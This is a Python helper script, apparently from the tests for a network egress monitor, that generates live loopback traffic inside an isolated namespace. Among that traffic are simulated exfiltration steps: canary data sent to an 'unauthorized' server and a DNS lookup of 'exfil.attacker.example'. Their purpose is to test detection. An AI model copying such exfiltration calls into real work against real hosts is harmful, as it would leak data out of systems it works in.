"""Run inside a fresh network namespace (unshare -n): real capture of real traffic.

Not a test module itself; started by test_monitor_live.py. Prints the run summary as JSON.
"""
import fcntl
import json
import socket
import struct
import sys
import threading
import time

sys.path.insert(0, sys.argv[1])  # backend/monitor
from capture import LiveCapture  # noqa: E402
from flows import EgressPolicy  # noqa: E402
from netparse import build_dns, parse_dns  # noqa: E402
from service import Monitor  # noqa: E402


def lo_up():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    ifr = struct.pack("16sH", b"lo", 0)
    flags = struct.unpack("16sH", fcntl.ioctl(s, 0x8913, ifr))[1]          # SIOCGIFFLAGS
    fcntl.ioctl(s, 0x8914, struct.pack("16sH", b"lo", flags | 0x1))      # SIOCSIFFLAGS: IFF_UP
    s.close()


def tcp_server(ip, port):
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((ip, port))
    srv.listen()

    def loop():
        while True:
            c, _ = srv.accept()
            c.recv(4096)
            c.sendall(b"HTTP/1.0 200 OK\r\n\r\nhello")
            c.close()
    threading.Thread(target=loop, daemon=True).start()


def dns_server(ip):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind((ip, 53))

    def loop():
        while True:
            data, addr = s.recvfrom(512)
            q = parse_dns(data)
            s.sendto(build_dns(q.txid, q.questions[0][0], True, "127.0.0.2"), addr)
    threading.Thread(target=loop, daemon=True).start()


def tcp_client(ip, port, payload):
    c = socket.socket()
    c.settimeout(2)
    try:
        c.connect((ip, port))
        c.sendall(payload)
        c.recv(4096)
    except OSError:
        pass
    finally:
        c.close()


def dns_query(name):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(2)
    s.sendto(build_dns(7, name), ("127.0.0.53", 53))
    s.recvfrom(512)
    s.close()


lo_up()
policy = EgressPolicy(allowed=[("127.0.0.1", 8080)], local_ips={"127.0.0.1"}, inbound_ports={8000},
                      dns_servers={"127.0.0.53"}, resolve=False)
monitor = Monitor(policy, "x" * 32)
monitor.capture = LiveCapture(monitor.on_packet)
monitor.capture.start()
tcp_server("127.0.0.1", 8080)     # the "model server" (permitted)
tcp_server("127.0.0.2", 9999)     # an outside server (unauthorized)
tcp_server("127.0.0.1", 8000)     # the target's own API (inbound)
dns_server("127.0.0.53")
time.sleep(0.3)
monitor.start_run("live-1")
tcp_client("127.0.0.1", 8080, b"POST /v1/chat/completions " + b"x" * 200)
tcp_client("127.0.0.2", 9999, b"CANARY-FIN-test " * 20)
tcp_client("127.0.0.3", 9998, b"nobody listens")
dns_query("exfil.attacker.example")
tcp_client("127.0.0.1", 8000, b"POST /run")
time.sleep(0.5)
status, summary = monitor.finish_run("live-1")
print(json.dumps(summary))
